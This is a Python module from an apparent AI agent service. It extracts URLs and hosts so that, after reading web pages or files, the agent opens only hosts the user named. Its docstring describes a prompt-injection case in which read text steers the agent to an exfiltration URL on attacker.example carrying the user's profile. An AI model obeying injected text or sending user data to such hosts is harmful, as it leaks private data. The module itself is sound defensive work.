"""Addresses in an action's inputs, and the hosts the reader named, for the rule after reading material.

Once a turn has read a web page or an attached file, the text read may try to make the agent open an
address that carries the reader's data out (`https://attacker.example/x?d=<the profile>`). From then
on in that turn an action that holds an address runs only for a host the reader named in their own
messages, and a proposal item only offers such an address. These helpers find the addresses and
the hosts; the loop and the proposal check apply the rule.
"""

import re
from collections.abc import Iterable
from typing import Any
from urllib.parse import urlsplit

from spyglass_service.radar import netguard

# Input names whose whole value is an address, whatever it looks like.
ADDRESS_KEYS = frozenset({"url", "website", "address", "link", "href", "feed_url", "page"})
# An address with a scheme anywhere in a text, or one that starts with "www.".
_WITH_SCHEME = re.compile(r"[a-z][a-z0-9+.\-]*://[^\s\"'<>()\[\]{}]+", re.IGNORECASE)
_WWW = re.compile(r"(?<![\w.])www\.[^\s\"'<>()\[\]{}]+", re.IGNORECASE)
# A host name in the reader's words: labels of letters, digits and dashes, ending in a word of letters.
_HOST_IN_TEXT = re.compile(
    r"(?<![\w.-])((?:[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?\.)+[a-z][a-z0-9-]{0,61}[a-z0-9])(?![\w-])",
    re.IGNORECASE)
# The longest address a proposal item may hold, and the longest shown detail.
MAX_ADDRESS = 500
MAX_SHOWN = 80
# How deep the inputs are searched; inputs are small, so this only stops a pathological value.
_MAX_DEPTH = 6


def _strings(value: Any, key: str | None, depth: int) -> Iterable[tuple[str | None, str]]:
    """Every text in `value` at any depth, with the name of the input it sits under."""
    if depth > _MAX_DEPTH:
        return
    if isinstance(value, str):
        yield key, value
    elif isinstance(value, dict):
        for name, inner in value.items():
            yield from _strings(inner, str(name).lower(), depth + 1)
    elif isinstance(value, list | tuple):
        for inner in value:
            yield from _strings(inner, key, depth + 1)


def addresses_in(args: Any) -> list[str]:
    """The addresses an action's inputs hold: values of address inputs, and links inside any text."""
    found: list[str] = []
    for key, text in _strings(args, None, 0):
        if key in ADDRESS_KEYS and text.strip():
            found.append(text.strip())
            continue
        found.extend(_WITH_SCHEME.findall(text))
        found.extend(_WWW.findall(text))
    return list(dict.fromkeys(found))


def _with_scheme(address: str) -> str:
    """The address with `https://` in front when it names no scheme."""
    text = address.strip()
    return text if "://" in text else f"https://{text}"


def _normal_host(host: str) -> str:
    """A host in one spelling: lower case, no trailing dot, no leading `www.`."""
    name = host.lower().rstrip(".")
    return name[4:] if name.startswith("www.") else name


def host_of(address: str) -> str | None:
    """The host an address points at, in its normal spelling; None when it names none."""
    try:
        host = urlsplit(_with_scheme(address)).hostname
    except ValueError:
        return None
    if not host or "." not in host or " " in address.strip():
        return None
    return _normal_host(host)


def hosts_named(texts: Iterable[str]) -> frozenset[str]:
    """Every host the reader wrote in `texts`: in links, bare names such as `example.org`, and e-mail addresses."""
    hosts: set[str] = set()
    for text in texts:
        for name in _HOST_IN_TEXT.findall(text or ""):
            hosts.add(_normal_host(name))
    return frozenset(hosts)


def host_allowed(address: str, named: frozenset[str]) -> bool:
    """Whether the address points at a host the reader named (the same host, with or without `www.`)."""
    host = host_of(address)
    return host is not None and host in named


def address_problem(address: str) -> str | None:
    """Why an address may not be offered in a proposal, or None when it is a public web address.

    Refused: longer than 500 characters, a user name or password in it, a scheme other than http and
    https, and any address the public-address check refuses (this computer, a private network).
    """
    if len(address) > MAX_ADDRESS:
        return "the address is too long"
    full = _with_scheme(address)
    try:
        parts = urlsplit(full)
    except ValueError:
        return "the address cannot be read"
    if parts.scheme.lower() not in ("http", "https"):
        return "the address is not a web address"
    if parts.username or parts.password or "@" in parts.netloc:
        return "the address holds a user name or password"
    try:
        public = netguard.is_public_url(full)
    except Exception:  # noqa: BLE001 -- the guard raises for some malformed addresses: a refusal
        public = False
    return None if public else "the address is not a public web address"


def shown_address(addresses: list[str], limit: int | None = MAX_SHOWN, *,
                  query: bool = False) -> str:
    """Host and path of the addresses, cut to `limit` characters (None: not cut).

    With `query`, the query and the fragment are shown too, so a label shows everything that
    opening the address would send.
    """
    shown = []
    for address in addresses:
        try:
            parts = urlsplit(_with_scheme(address))
        except ValueError:
            continue
        host = (parts.hostname or "").rstrip(".")
        path = parts.path if parts.path not in ("", "/") else ""
        rest = ""
        if query:
            rest = (f"?{parts.query}" if parts.query else "") + (
                f"#{parts.fragment}" if parts.fragment else "")
        shown.append(f"{host}{path}{rest}")
    joined = " | ".join(s for s in shown if s)
    return joined if limit is None else joined[:limit]
